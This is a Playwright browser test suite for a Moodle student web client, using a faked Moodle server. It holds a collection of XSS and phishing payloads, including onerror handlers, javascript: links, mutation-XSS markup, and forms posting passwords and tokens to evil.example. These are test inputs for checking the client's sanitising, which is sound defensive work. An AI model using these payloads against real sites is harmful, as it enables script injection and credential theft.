// End-to-end check in real browsers against a made-up Moodle. No network: any
// request to an address the test doesn't fake is aborted and reported.
//   cd tests_js && npm install && npx playwright install && npm run browser
// Add SITE_DIR=dist to check the packed site that gets published.
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdirSync } from "node:fs";
import { fileURLToPath } from "node:url";
import jsQR from "jsqr";
import * as playwright from "playwright";
import { start } from "./serve.mjs";

const BASE = "https://moodle.example.edu";
const TOKEN = "0123456789abcdef0123456789abcdef";
const OTHER = "https://learn.example.org"; // a second Moodle
const PDF = "%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>endobj\ntrailer<</Root 1 0 R>>";
const now = Math.floor(Date.now() / 1000);
const DAY = 86400;
const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64");

// Each of these sets window.pwned, or loads evil.example, if it gets through.
const HOSTILE = `
  <p class="connection-card" id="main" style="position:fixed;inset:0" onclick="window.pwned=1">Welcome <strong>everyone</strong></p>
  <script>window.pwned=1</script><img src=x onerror="window.pwned=1"><svg onload="window.pwned=1"><script>window.pwned=1</script></svg>
  <a href="javascript:window.pwned=1">bad link</a> <a href=" java&#9;script:window.pwned=1">tab link</a> <a href="data:text/html,<script>1</script>">data link</a>
  <a href="https://example.org/reading">good link</a>
  <iframe srcdoc="<script>parent.pwned=1</script>"></iframe><object data="https://evil.example/o"></object><embed src="https://evil.example/e">
  <form action="https://evil.example/f"><input name="password"><button>Sign in again</button></form>
  
  <template><img src=x onerror="window.pwned=1"></template><base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example">
  <link rel="stylesheet" href="https://evil.example/s.css"><style>body{display:none}</style>
  <img src="https://evil.example/pixel.gif" alt="tracker"><img src="${BASE}/pluginfile.php/9/intro/diagram.png" alt="A diagram">
  <img src="https://moodle.example.edu.evil.example/pluginfile.php/9/x.png" alt="lookalike">
  <noscript><p title="</noscript><img src=x onerror=window.pwned=1>"></noscript>
  <math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;img src=1 onerror=window.pwned=1&gt;">
  </table></mtext></math>`; // last: these swallow what follows

const LONG = "A very long course name about introductory mechanics thermodynamics and electromagnetism for engineers";
const wide = "<table><tr>" + "<td>Wide_unbreakable_cell_content</td>".repeat(12) + "</tr></table>";

// Behaves like Moodle's question engine: a question that arrives without its
// sequencecheck is left alone, one that arrives with it loses every field that
// is missing, and the answer is "status: true" either way.
const quizServer = {
  reset() {
    this.attempts = [];
    this.saved = { 1: {}, 2: {}, 3: { answer: "<p>First thoughts</p>" }, 5: {}, 6: {} };
    this.drop = false;
    this.drag = false;
    this.deep = false;
    this.offline = false;
  },
  questions() {
    const seq = (s) => `<input type="hidden" name="q90:${s}_:sequencecheck" value="1">`;
    const wrap = (s, body) => `<div class="que"><div class="info"><h3 class="no">Question ${s}</h3><input type="checkbox" name="q90:${s}_:flagged" value="1" checked></div>
      <div class="content"><div class="formulation"><h4 class="accesshide">Question text</h4>${seq(s)}${body}</div></div></div><script>window.pwned=1</scr` + `ipt>`;
    const now2 = this.saved;
    const choice = (s, v, text, type = "radio", name = "answer") => `<div class="r0">${type === "checkbox" ? `<input type="hidden" name="q90:${s}_${name}" value="0">` : ""}<input type="${type}" name="q90:${s}_${name}" value="${v}" id="q90:${s}_${name}${v}" aria-labelledby="q90:${s}_${name}${v}_label" ${String(now2[s][name]) === String(v) ? "checked" : ""}>
      <div id="q90:${s}_${name}${v}_label" data-region="answer-label"><span class="answernumber">${v}. </span><div><p>${text}</p></div></div></div>`;
    const list = [
      { slot: 1, page: 0, type: "multichoice", html: wrap(1, `<div class="qtext">${HOSTILE.split("<noscript>")[0]}<math><mfrac><mi>x</mi><mn>2</mn></mfrac><mtext><img src=x onerror="window.pwned=1"></mtext></math>
        <form action="https://evil.example"><input name="password" type="password"><input name="wstoken" value="steal"><button name="q90:1_-submit">Check</button></form></div>
        <fieldset><legend>Select one:</legend>${choice(1, 0, "Newton")}${choice(1, 1, "Joule <img src=x onerror=window.pwned=1>")}<div class="qtype_multichoice_clearchoice sr-only"><input type="radio" name="q90:1_answer" value="-1" ${now2[1].answer === undefined ? "checked" : ""}><label>Clear</label></div></fieldset>`) },
      { slot: 2, page: 0, type: "numerical", html: wrap(2, `<p>How many metres?</p><label for="q90:2_answer">Answer:</label><input type="text" name="q90:2_answer" id="q90:2_answer" size="30" value="${now2[2].answer ?? ""}">`) },
      { slot: 3, page: 0, type: "essay", html: wrap(3, `<p>Explain.</p><textarea name="q90:3_answer" rows="10" aria-label="Your essay">${(now2[3].answer ?? "").replaceAll("&", "&amp;").replaceAll("<", "&lt;")}</textarea><input type="hidden" name="q90:3_answerformat" value="1">`) },
      { slot: 4, page: 1, type: "description", html: wrap(4, "<p>Read this.</p>") },
      { slot: 5, page: 1, type: "match", html: wrap(5, `<table><tr><td>Force</td><td><label for="q90:5_sub0">Unit</label><select name="q90:5_sub0" id="q90:5_sub0"><option value="0">Choose...</option><option value="1" ${now2[5].sub0 === "1" ? "selected" : ""}>newton</option></select></td></tr></table>`) },
      { slot: 6, page: 1, type: "multichoice", html: wrap(6, choice(6, 1, "Mass", "checkbox", "choice0") + choice(6, 1, "Speed", "checkbox", "choice1")) },
    ];
    if (this.deep) list.push({ slot: 7, page: 1, type: "multianswer", html: wrap(7, `<input name="q90:7_sub1_answer" aria-label="Near">${"<span>".repeat(85)}<input name="q90:7_sub2_answer" value="kept">`) });
    if (this.drag) list.push({ slot: 7, page: 1, type: "ddwtos", html: wrap(7, `<p>Drag here</p><input type="hidden" name="q90:7_p1" value="2">`) });
    return list.map((q) => ({ ...q, questionnumber: q.slot === 4 ? "i" : String(q.slot), maxmark: 1, status: "Not yet answered", stateclass: "notyetanswered", flagged: false, lastactiontime: Math.floor(Date.now() / 1000), sequencecheck: 1 }));
  },
  take(body) {
    const data = {};
    for (let i = 0; body.has(`data[${i}][name]`); i++) data[body.get(`data[${i}][name]`)] = body.get(`data[${i}][value]`);
    if (this.drop) return;
    for (const slot of Object.keys(this.saved)) {
      if (!(`q90:${slot}_:sequencecheck` in data)) continue;
      this.saved[slot] = Object.fromEntries(Object.entries(data).filter(([n]) => n.startsWith(`q90:${slot}_`) && !n.endsWith("sequencecheck")).map(([n, v]) => [n.slice(`q90:${slot}_`.length), v]));
    }
  },
  answers: {
    mod_quiz_get_user_attempts: (b) => ({ attempts: b.get("quizid") === "601" ? quizServer.attempts : [], warnings: [] }),
    mod_quiz_get_user_best_grade: () => ({ hasgrade: true, grade: 8 }),
    mod_quiz_get_quiz_access_information: () => ({ canattempt: true, accessrules: ["Attempts allowed: 2"], activerulenames: ["quizaccess_password"], preventaccessreasons: [] }),
    mod_quiz_get_attempt_access_information: () => ({ isfinished: false, preventnewattemptreasons: [], endtime: Math.floor(Date.now() / 1000) + 3600 }),
    mod_quiz_start_attempt: (b) => {
      if (b.get("preflightdata[0][value]") !== "open sesame") return { exception: "x", errorcode: "The password entered was incorrect", message: "x" };
      quizServer.attempts.push({ id: 900, attempt: 1, state: "inprogress", timestart: now, sumgrades: null });
      return { attempt: { id: 900 }, warnings: [] };
    },
    mod_quiz_get_attempt_data: (b) => {
      if (quizServer.attempts[0]?.state === "finished") return { exception: "x", errorcode: "attemptalreadyclosed" };
      if (b.get("preflightdata[0][value]") !== "open sesame") return { exception: "x", errorcode: "The password entered was incorrect" };
      return { attempt: { id: 900, quiz: 601, uniqueid: 90, attempt: 1 }, nextpage: b.get("page") === "0" ? 1 : -1, questions: quizServer.questions().filter((q) => String(q.page) === b.get("page")), messages: [], warnings: [] };
    },
    mod_quiz_get_attempt_summary: () => ({ questions: quizServer.questions(), warnings: [] }),
    mod_quiz_save_attempt: (b) => (quizServer.take(b), { status: true, warnings: [] }),
    mod_quiz_process_attempt: (b) => {
      quizServer.take(b);
      if (b.get("finishattempt") === "1") Object.assign(quizServer.attempts[0], { state: "finished", timefinish: now, sumgrades: 4 });
      return { state: "finished", warnings: [] };
    },
    mod_quiz_get_attempt_review: () => ({ grade: "8", attempt: { quiz: 601, uniqueid: 90, attempt: 1, timefinish: now }, additionaldata: [{ id: "feedback", title: "Feedback", content: HOSTILE }],
      questions: quizServer.questions().map((q) => ({ ...q, status: "Correct", mark: "1.00" })), warnings: [] }),
  },
};
quizServer.reset();

const answers = {
  ...Object.fromEntries(["core_course_set_favourite_courses", "core_message_mark_all_notifications_as_read", "core_message_mark_all_conversation_messages_as_read", "core_user_update_user_preferences"].map((name) => [name, () => null])),
  core_completion_update_activity_completion_status_manually: () => ({ status: true, warnings: [] }),
  mod_choice_submit_choice_response: () => ({ answers: [], warnings: [] }),
  mod_forum_add_discussion_post: () => ({ postid: 9003, warnings: [] }),
  mod_forum_add_discussion: () => ({ discussionid: 801, warnings: [] }),
  mod_forum_set_subscription_state: () => ({ userstate: { subscribed: false } }),
  core_message_send_messages_to_conversation: () => [{ id: 3 }],
  core_message_get_conversations: () => ({ conversations: [{ id: 44, name: "", unreadcount: 2, members: [{ id: 8, fullname: "Alex <img src=x onerror=window.pwned=1>" }], messages: [{ text: HOSTILE, timecreated: now }] }] }),
  core_message_get_conversation_messages: () => ({ members: [{ id: 8, fullname: "Alex" }], messages: [{ id: 1, useridfrom: 8, text: HOSTILE, timecreated: now - 60 }, { id: 2, useridfrom: 7, text: "<p>Hi</p>", timecreated: now }] }),
  core_user_get_user_preferences: () => ({ preferences: [{ name: "message_provider_x", value: "email" }, { name: "htmleditor", value: "" }] }),
  core_calendar_get_calendar_export_token: () => ({ token: "calendarsecret" }),
  core_webservice_get_site_info: () => ({ userid: 7, siteurl: BASE, sitename: "Example College", fullname: "Sam Rivera" }),
  core_enrol_get_users_courses: () => [
    { id: 101, category: 1, shortname: "PHYS101", fullname: "Physics 101 &amp; Lab", visible: 1, isfavourite: true, lastaccess: now },
    { id: 102, shortname: "LONG", fullname: LONG, visible: 1, isfavourite: false, lastaccess: 0 },
  ],
  core_course_get_contents: () => [{ id: 1, name: "Week 1 <img src=x onerror=window.pwned=1>", summary: HOSTILE + wide, uservisible: true, modules: [
    { id: 11, instance: 1, name: "Notes", modname: "resource", modplural: "Files", uservisible: true, url: BASE + "/mod/resource/view.php?id=11", contents: [
      { type: "file", filename: "evil\u202Efdp.html", fileurl: BASE + "/webservice/pluginfile.php/9/notes.html?forcedownload=1", filesize: 2048, mimetype: "text/html" },
      { type: "file", filename: "planted.pdf", fileurl: "https://evil.example/pluginfile.php/9/planted.pdf", filesize: 1, mimetype: "application/pdf" }] },
    { id: 12, instance: 2, name: "Hidden quiz", modname: "quiz", modplural: "Quizzes", uservisible: false },
    { id: 13, instance: 3, name: "Reading page", modname: "page", modplural: "Pages", uservisible: true, url: BASE + "/mod/page/view.php?id=13" },
    { id: 14, instance: 4, name: "Pick a slot", modname: "choice", modplural: "Choices", uservisible: true, url: BASE + "/mod/choice/view.php?id=14" },
    { id: 15, instance: 701, name: "Announcements", modname: "forum", modplural: "Forums", uservisible: true },
    { id: 21, instance: 501, name: "Lab report", modname: "assign", modplural: "Assignments", uservisible: true },
    { id: 16, instance: 5, name: "Slides", modname: "resource", modplural: "Files", uservisible: true, contents: [
      { type: "file", filename: "slides.pdf", fileurl: BASE + "/webservice/pluginfile.php/9/slides.pdf", filesize: 300, mimetype: "application/pdf" },
      { type: "file", filename: "fake.pdf", fileurl: BASE + "/webservice/pluginfile.php/9/fake.pdf", filesize: 300, mimetype: "application/pdf" }] }] },
    { id: 2, name: "Week 2", summary: "", uservisible: true, modules: [] }],
  core_course_get_categories: () => [{ id: 1, name: "Science", sortorder: 1 }],
  core_completion_get_activities_completion_status: () => ({ statuses: [{ cmid: 11, state: 1, tracking: 1 }, { cmid: 13, state: 0, tracking: 1 }], warnings: [] }),
  core_calendar_get_action_events_by_timesort: () => ({ events: [{ id: 5, name: "Quiz 9 opens", modulename: "quiz", timesort: now + 3 * DAY, url: BASE + "/mod/quiz/view.php?id=99", course: { id: 101, fullname: "Physics 101" } }] }),
  mod_page_get_pages_by_courses: () => ({ pages: [{ id: 3, content: HOSTILE }], warnings: [] }),
  mod_choice_get_choices_by_courses: () => ({ choices: [{ id: 4, intro: HOSTILE, timeclose: now + DAY, showresults: 3, allowupdate: true, publish: true }], warnings: [] }),
  mod_choice_get_choice_options: () => ({ options: [{ id: 1, text: "Monday <img src=x onerror=window.pwned=1>", countanswers: 3, checked: true }, { id: 2, text: "Tuesday", countanswers: 1 }], warnings: [] }),
  mod_forum_get_discussion_posts: () => ({ forumid: 701, posts: [{ id: 9001, subject: "Welcome", parentid: null, capabilities: { reply: true }, author: { fullname: "Dr Lee" }, timecreated: now - DAY, message: HOSTILE },
    { id: 9002, subject: "Re: Welcome", parentid: 9001, author: { fullname: "Sam Rivera" }, timecreated: now, message: "<p>Thanks</p>" }], warnings: [] }),
  mod_assign_get_assignments: () => ({ courses: [{ id: 101, assignments: [
    { id: 501, cmid: 21, course: 101, name: "Lab report", duedate: now + 2 * DAY, cutoffdate: now + 4 * DAY, grade: 20, intro: HOSTILE, introattachments: [{ filename: "brief.pdf", fileurl: BASE + "/webservice/pluginfile.php/9/slides.pdf", filesize: 300, mimetype: "application/pdf" }] },
    { id: 502, cmid: 22, course: 101, name: "Late essay", duedate: now - 2 * DAY, cutoffdate: now + DAY, grade: 20, intro: "" }] }], warnings: [] }),
  mod_assign_get_submission_status: () => ({ lastattempt: { submission: { status: "new" }, graded: false }, warnings: [] }),
  mod_quiz_get_quizzes_by_courses: () => ({ quizzes: [{ id: 601, coursemodule: 31, course: 101, name: "Quiz 1: Basics", timeopen: 0, timeclose: now + 5 * DAY, timelimit: 3600, attempts: 2, grade: 10, sumgrades: 5, navmethod: "free", overduehandling: "autosubmit", intro: HOSTILE },
    { id: 602, coursemodule: 32, course: 101, name: "Quiz 2: Dragging", timeopen: 0, timeclose: now - DAY, attempts: 0, grade: 10, sumgrades: 5, navmethod: "free" }], warnings: [] }),
  ...quizServer.answers,
  gradereport_user_get_grade_items: () => ({ usergrades: [{ courseid: 101, gradeitems: [
    { id: 1, itemname: "Tutorial test 1", itemtype: "manual", graderaw: 8, grademax: 10, gradeformatted: "8.00", percentageformatted: "80.00 %", feedback: HOSTILE },
    { id: 2, itemname: "Test 2", itemtype: "manual", graderaw: null, grademax: 10, gradeformatted: "-", gradeishidden: true },
    { id: 3, itemname: null, itemtype: "course", graderaw: 80, grademax: 100, gradeformatted: "80.00" }] }], warnings: [] }),
  core_calendar_get_calendar_events: () => ({ events: [{ id: 1, name: "Lab report is due", description: HOSTILE, timestart: now + DAY, timeduration: 0, courseid: 101, modulename: "assign", eventtype: "due" }], warnings: [] }),
  mod_forum_get_forums_by_courses: () => [{ id: 701, cmid: 15, course: 101, intro: HOSTILE, type: "news", name: "Announcements", cancreatediscussions: true }],
  mod_forum_get_forum_discussions: () => ({ discussions: [{ id: 9001, discussion: 801, name: "Welcome", message: HOSTILE, userfullname: "Dr Lee", timemodified: now - DAY, created: now - DAY }], warnings: [] }),
  message_popup_get_popup_notifications: () => ({ notifications: [{ id: 1, subject: "New mark", fullmessage: "plain", fullmessagehtml: HOSTILE, timecreated: now, read: false, contexturl: "javascript:window.pwned=1" }], unreadcount: 1 }),
};

async function run(name, part) {
  const server = await start();
  const site = `http://127.0.0.1:${server.address().port}`;
  const browser = await playwright[name].launch({
    // Playwright's default browsers have no PDF viewer. This setting adds
    // Firefox's; for Chromium's, set CHROMIUM to the path of a full build.
    ...(name === "chromium" && { executablePath: process.env.CHROMIUM }),
    ...(name === "firefox" && { firefoxUserPrefs: { "pdfjs.disabled": false } }),
  });
  const shots = process.env.SHOTS;
  const problems = [];
  const requests = [];
  const state = { config: true, expired: false, launch: null };

  async function open(options = {}) {
    const context = await browser.newContext({ viewport: { width: 1200, height: 850 }, acceptDownloads: true, ...options });
    await context.route((url) => url.origin !== site && !["blob:", "data:", "chrome-extension:", "chrome:"].includes(url.protocol), async (route) => {
      const request = route.request();
      const url = new URL(request.url());
      const body = new URLSearchParams(request.postData() || "");
      requests.push({ url: request.url(), method: request.method(), headers: request.headers(), body });
      const reply = async (data) => route.fulfill({ status: 200, headers: { "Access-Control-Allow-Origin": "*" }, contentType: "application/json", body: JSON.stringify(await data) });
      if (![BASE, OTHER].includes(url.origin)) {
        problems.push("request to " + (url.origin === "null" ? url.href.slice(0, 60) : url.origin));
        return route.abort();
      }
      if (url.pathname.endsWith("/launch.php")) {
        state.launch = url;
        return route.fulfill({ status: 200, contentType: "text/html", body: "University sign-in" });
      }
      if (quizServer.offline) return route.abort();
      if (request.method() !== "POST") problems.push("non-POST to Moodle: " + request.url());
      if (request.url().includes(TOKEN)) problems.push("token in a URL");
      if (url.pathname.endsWith("/service-nologin.php")) {
        if (!state.config) return route.abort();
        return reply([{ error: false, data: { wwwroot: url.origin, enablewebservices: 1, enablemobilewebservice: 1, typeoflogin: 1, sitename: "Example College" } }]);
      }
      if (url.pathname.endsWith("/login/token.php")) {
        if (body.get("username") === "slow") await new Promise((r) => setTimeout(r, 1500));
        return reply(body.get("password") === "right" ? { token: TOKEN, privatetoken: "neverstored" } : { error: "no", errorcode: "invalidlogin" });
      }
      if (url.pathname.startsWith("/webservice/pluginfile.php/")) {
        if (url.pathname.includes("/slow/")) await new Promise((r) => setTimeout(r, 300));
        if (url.pathname.endsWith("/slides.pdf")) return route.fulfill({ status: 200, headers: { "Access-Control-Allow-Origin": "*" }, contentType: "text/html", body: PDF });
        return route.fulfill({ status: 200, headers: { "Access-Control-Allow-Origin": "*" }, contentType: url.pathname.endsWith(".png") ? "image/png" : "text/html", body: url.pathname.endsWith(".png") ? PNG : "<script>opener.pwned=1</script>" });
      }
      if (state.expired) return reply({ exception: "x", errorcode: "invalidtoken", message: "Invalid token" });
      if (url.origin === OTHER && body.get("wsfunction") === "core_webservice_get_site_info") return reply({ userid: 9, siteurl: OTHER, sitename: "Other College", fullname: "Sam Rivera" });
      if (url.origin === OTHER && body.get("wsfunction") === "core_enrol_get_users_courses") return reply([{ id: 101, shortname: "ART", fullname: "Painting", visible: 1 }]);
      if (url.pathname === "/webservice/upload.php") {
        const sent = request.postDataBuffer()?.toString("latin1") ?? "";
        const file = /filename="([^"]+)"/.exec(sent)?.[1];
        if (!file || !sent.includes(TOKEN)) problems.push("bad upload");
        return reply(answers.upload(file));
      }
      if (state.hold?.(body)) await state.held; // an answer that takes its time
      const answer = answers[body.get("wsfunction")];
      if (!answer || body.get("wstoken") !== TOKEN) problems.push("unexpected call " + body.get("wsfunction"));
      return reply(answer ? answer(body) : { exception: "x", errorcode: "invalidparameter" });
    });
    context.setDefaultTimeout(6000);
    const page = await context.newPage();
    page.on("pageerror", (error) => problems.push("page error: " + error.message));
    page.on("console", (message) => {
      if (message.type() === "error" && !/ERR_FAILED|Failed to load resource|NetworkError|access control|due to|Cross-Origin Request Blocked|base-uri|Refused to apply a stylesheet|resource:\/\/pdf\.js/i.test(message.text())) problems.push("console: " + message.text());
    });
    return { context, page };
  }

  // Polled from here: the site's CSP rightly blocks Playwright's in-page eval.
  const until = async (page, check, what) => {
    for (let i = 0; i < 100; i++) {
      if (await page.evaluate(check)) return;
      await page.waitForTimeout(50);
    }
    throw new Error(`${name}: timed out waiting for ${what}. Problems so far: ${JSON.stringify(problems)}`);
  };
  const settled = (page) => until(page, () => !document.querySelector("#main[aria-busy], #main[data-filling], #main .loading"), "the page to load");
  const go = async (page, hash) => {
    await page.evaluate((h) => { location.hash = h; }, hash);
    await page.waitForTimeout(80);
    await settled(page);
    await page.waitForTimeout(120);
  };
  const stored = (page) => page.evaluate(() => JSON.stringify([{ ...localStorage }, { ...sessionStorage }]));
  const address = async (page, value) => {
    await page.getByLabel("Moodle site address").fill(value);
    await page.getByRole("button", { name: "Continue" }).click();
  };

  const signIn = async (page, username) => {
    await address(page, BASE);
    await page.getByLabel("Username").fill(username);
    await page.getByLabel("Password").fill("right");
    await page.getByRole("button", { name: "Sign in", exact: true }).click();
  };

  const changes = () => requests.map((r) => [r.body.get("wsfunction") || "", r.body]).filter(([fn]) => /_(add|set|update|submit|mark|send|save|start|process)_/.test(fn));

  // Each click sends its change once, with the right ids.
  async function acting(page) {
    const expectChange = async (name, fields, click) => {
      const before = changes().length;
      await click();
      for (let i = 0; i < 60 && changes().length === before; i++) await page.waitForTimeout(50);
      await settled(page);
      await page.waitForTimeout(150);
      const made = changes().slice(before);
      assert.equal(made.length, 1, `${name}: sent ${made.length} times`);
      assert.equal(made[0][0], name);
      for (const [key, value] of Object.entries(fields)) assert.equal(made[0][1].get(key), value, `${name} ${key}`);
    };
    await go(page, "#/courses");
    await expectChange("core_course_set_favourite_courses", { "courses[0][id]": "102", "courses[0][favourite]": "1" },
      () => page.getByRole("button", { name: `Star ${LONG}` }).click());
    await page.getByRole("heading", { name: "Starred (2)" }).waitFor();
    await go(page, "#/course/101?item=13");
    await expectChange("core_completion_update_activity_completion_status_manually", { cmid: "13", completed: "1" },
      () => page.getByRole("button", { name: "Mark as done: Reading page" }).dblclick());
    await page.getByText("2 of 2 activities complete").waitFor();
    await page.getByRole("button", { name: "Open activity: Pick a slot" }).click();
    await page.getByRole("radio", { name: /Tuesday/ }).check();
    await expectChange("mod_choice_submit_choice_response", { choiceid: "4", "responses[0]": "2" }, () => page.getByRole("button", { name: "Change my vote" }).click());
    await go(page, "#/discussion/801");
    await page.getByRole("button", { name: "Reply to Dr Lee" }).click();
    await page.keyboard.type("Thanks <b>");
    if (shots) await page.screenshot({ path: `${shots}/${name}-reply.png`, fullPage: true });
    await expectChange("mod_forum_add_discussion_post", { postid: "9001", message: "<p>Thanks &lt;b&gt;</p>" }, () => page.getByRole("button", { name: "Post reply" }).click());
    await expectChange("mod_forum_set_subscription_state", { discussionid: "801", targetstate: "0" }, () => page.getByRole("button", { name: "Mute", exact: true }).click());
    await page.getByText("Muted: no more").waitFor();
    await go(page, "#/forum/701");
    await page.getByText("Start a discussion").click();
    await page.getByLabel("Subject").fill("Question");
    await page.getByLabel("Message").fill("Hello");
    const add = answers.mod_forum_add_discussion;
    answers.mod_forum_add_discussion = () => ({ exception: "x", errorcode: "cannotcreatediscussion" });
    await expectChange("mod_forum_add_discussion", { forumid: "701" }, () => page.getByRole("button", { name: "Post", exact: true }).click());
    await page.getByText("can't start a discussion").waitFor();
    assert.equal(await page.getByLabel("Message").inputValue(), "Hello", "a failed post keeps the text");
    answers.mod_forum_add_discussion = add;
    await expectChange("mod_forum_add_discussion", { subject: "Question" }, () => page.getByRole("button", { name: "Post", exact: true }).click());
    await until(page, () => location.hash.startsWith("#/discussion/801"), "the new discussion");
    await go(page, "#/notifications");
    await expectChange("core_message_mark_all_notifications_as_read", { useridto: "7" }, () => page.getByRole("button", { name: "Mark all as read" }).click());
    await go(page, "#/messages/44");
    await expectChange("core_message_mark_all_conversation_messages_as_read", { conversationid: "44" }, () => page.getByRole("button", { name: "Mark as read" }).click());
    await page.getByLabel("Message to Alex").fill("Hi");
    await expectChange("core_message_send_messages_to_conversation", { conversationid: "44", "messages[0][text]": "Hi" }, () => page.getByRole("button", { name: "Send" }).click());
    await go(page, "#/settings");
    await page.getByLabel("message_provider_x", { exact: true }).fill("popup");
    await expectChange("core_user_update_user_preferences", { "preferences[0][type]": "message_provider_x", "preferences[0][value]": "popup" }, () => page.getByRole("button", { name: "Save: message_provider_x" }).click());
    await page.getByText("didn't keep that change").waitFor();
    assert.ok(!(await page.content()).includes("calendarsecret"));
    // Light, whatever the device says, until the student picks something else.
    const colours = () => page.evaluate(() => getComputedStyle(document.documentElement).colorScheme);
    await page.emulateMedia({ colorScheme: "dark" });
    assert.equal(await colours(), "light");
    await page.getByRole("radio", { name: "Match my device" }).check();
    assert.equal(await colours(), "dark");
    await page.emulateMedia({ colorScheme: "light" });
    await until(page, () => getComputedStyle(document.documentElement).colorScheme === "light", "the device's own change");
    await page.getByRole("radio", { name: /^Dark/ }).check();
    assert.equal(await colours(), "dark");
    await page.getByRole("radio", { name: /^Light/ }).check();
    // A font is used at once, comes from us, and is still there after a reload.
    for (const [name, family] of [["Easiest to read", "Atkinson Hyperlegible"], ["Warm", "Figtree"], ["Modern", "Poppins"]]) {
      await page.getByRole("radio", { name }).check();
      const used = await page.evaluate(async () => { await document.fonts.ready; const { fontFamily } = getComputedStyle(document.body); return [fontFamily, (await document.fonts.load(`16px ${fontFamily}`)).length]; });
      assert.ok(used[0].replace(/"/g, "").startsWith(family) && used[1] > 0, `${name}: ${used}`);
    }
    await page.reload();
    await settled(page);
    assert.ok(await page.getByRole("radio", { name: "Modern" }).isChecked());
    assert.match(await page.evaluate(() => getComputedStyle(document.body).fontFamily), /^"?Poppins/);
    await page.getByRole("button", { name: "Show my calendar address" }).click();
    assert.match(await page.getByLabel("Your calendar address").inputValue(), /calendarsecret/);
    await go(page, "#/account");
    await page.getByRole("button", { name: "Check the connection" }).click();
    await page.getByText("Not offered by this Moodle").first().waitFor();
  }

  // Pages show what has arrived while the rest is still on its way.
  async function fillingIn(page) {
    let release;
    const wait = async (hold, hash, during, after) => {
      await go(page, "#/bookmarks");
      await page.evaluate(() => { location.hash = "#/bookmarks"; });
      await page.reload(); // forget earlier answers
      await settled(page);
      state.hold = hold;
      state.held = new Promise((done) => { release = done; });
      await page.evaluate((h) => { location.hash = h; }, hash);
      await during();
      assert.ok(await page.evaluate(() => "filling" in document.querySelector("#main").dataset), hash + " is still filling in");
      state.hold = null;
      release();
      await settled(page);
      await after();
    };
    const main = page.locator("#main");
    const slowCourse = (b) => b.get("wsfunction") === "gradereport_user_get_grade_items" && b.get("courseid") !== "101";
    await wait(slowCourse, "#/grades", async () => {
      await main.locator(".grade-table").first().waitFor();
      assert.ok(await main.getByText("Loading…").count() > 0, "the slow courses say so");
      await page.getByLabel("Only show items with a mark").check();
    }, async () => assert.equal(await main.getByText("Loading…").count(), 0));
    await wait((b) => b.get("wsfunction") === "mod_assign_get_submission_status", "#/assignments", async () => {
      await main.getByText("Checking…").first().waitFor();
      await main.getByRole("link", { name: "Lab report", exact: true }).focus();
    }, async () => {
      assert.equal(await main.getByText("Checking…").count(), 0);
      assert.equal(await page.evaluate(() => document.activeElement.textContent), "Lab report", "the keyboard stays where it was");
    });
    await wait((b) => b.get("wsfunction") === "mod_quiz_get_user_attempts", "#/quizzes", () => main.getByText("Checking…").first().waitFor(),
      async () => assert.equal(await main.getByText("Checking…").count(), 0));
    await wait((b) => /submission_status|user_attempts/.test(b.get("wsfunction")), "#/today", async () => {
      await main.getByRole("link", { name: "All announcements" }).waitFor();
      await main.getByText("Checking your work…").waitFor();
    }, async () => assert.equal(await main.getByText("Checking your work…").count(), 0));
    await wait((b) => b.get("wsfunction") === "mod_forum_get_forum_discussions", "#/announcements", () => main.getByText("Loading announcements…").waitFor(),
      async () => assert.equal(await main.getByText("Loading announcements…").count(), 0));
  }

  async function takeQuiz(page) {
    quizServer.reset();
    const saves = () => changes().filter(([fn]) => fn === "mod_quiz_save_attempt").map(([, body]) => [...body.entries()].filter(([k]) => /^data.*\[name\]$/.test(k)).map(([, v]) => v));
    const saved = async (text = "Saved at") => { await page.waitForTimeout(100); await page.locator(".quiz-bar").getByText(text).first().waitFor(); };
    await go(page, "#/quizzes");
    await page.getByRole("link", { name: "Quiz 1: Basics", exact: true }).click();
    await page.getByText("you get 1 hour").waitFor();
    await page.getByLabel("Quiz password").fill("wrong");
    await page.getByRole("button", { name: "Start the quiz" }).click();
    await page.getByText("didn't accept that quiz password").waitFor();
    await page.getByLabel("Quiz password").fill("open sesame");
    await page.getByRole("button", { name: "Start the quiz" }).click();
    await until(page, () => location.hash.startsWith("#/quiz/31/attempt/900"), "the attempt");
    await settled(page);
    const sheet = page.locator(".questions");
    assert.equal(await sheet.locator("form, iframe, script, button[name], input[type=password], input[name=wstoken], input[name*=flagged], input[value='-1']").count(), 0);
    assert.equal(await sheet.locator("math mfrac").count(), 1);
    assert.equal(await sheet.locator("math img").count(), 0);
    assert.equal(await page.getByLabel("Your essay").inputValue(), "First thoughts");
    assert.equal(saves().length, 0, "opening an attempt saves nothing");

    await page.getByText("Newton", { exact: true }).click();
    await saved();
    assert.deepEqual(saves().at(-1), ["q90:1_:sequencecheck", "q90:1_answer"], "only the changed question is sent");
    await page.getByLabel("Answer:").fill("12");
    await page.getByLabel("Your essay").fill("a < b\n\nnext");
    await page.getByLabel("Unit").selectOption("1");
    await page.getByText("Speed").click();
    await page.waitForTimeout(1200);
    await saved();
    assert.deepEqual(quizServer.saved, { 1: { answer: "0" }, 2: { answer: "12" }, 3: { answer: "<p>a &lt; b</p><p>next</p>", answerformat: "1" }, 5: { sub0: "1" }, 6: { choice0: "0", choice1: "1" } });
    if (shots) {
      await page.screenshot({ path: `${shots}/${name}-quiz.png`, fullPage: true });
      await page.setViewportSize({ width: 360, height: 780 });
      await page.screenshot({ path: `${shots}/${name}-quiz-360.png`, fullPage: true });
      await page.setViewportSize({ width: 1200, height: 850 });
    }

    quizServer.drop = true; // Moodle says "saved" and forgets the answer
    await page.getByLabel("Answer:").fill("13");
    await page.getByText("didn't keep your answer to question 2").waitFor();
    quizServer.drop = false;
    await page.getByRole("button", { name: "Clear my choice" }).click();
    await page.getByLabel("Answer:").fill("14");
    await page.waitForTimeout(1200);
    await saved();
    assert.deepEqual([quizServer.saved[1], quizServer.saved[2]], [{}, { answer: "14" }]);

    // The warning stays until that answer is really saved.
    quizServer.drop = true;
    await page.getByLabel("Answer:").fill("16");
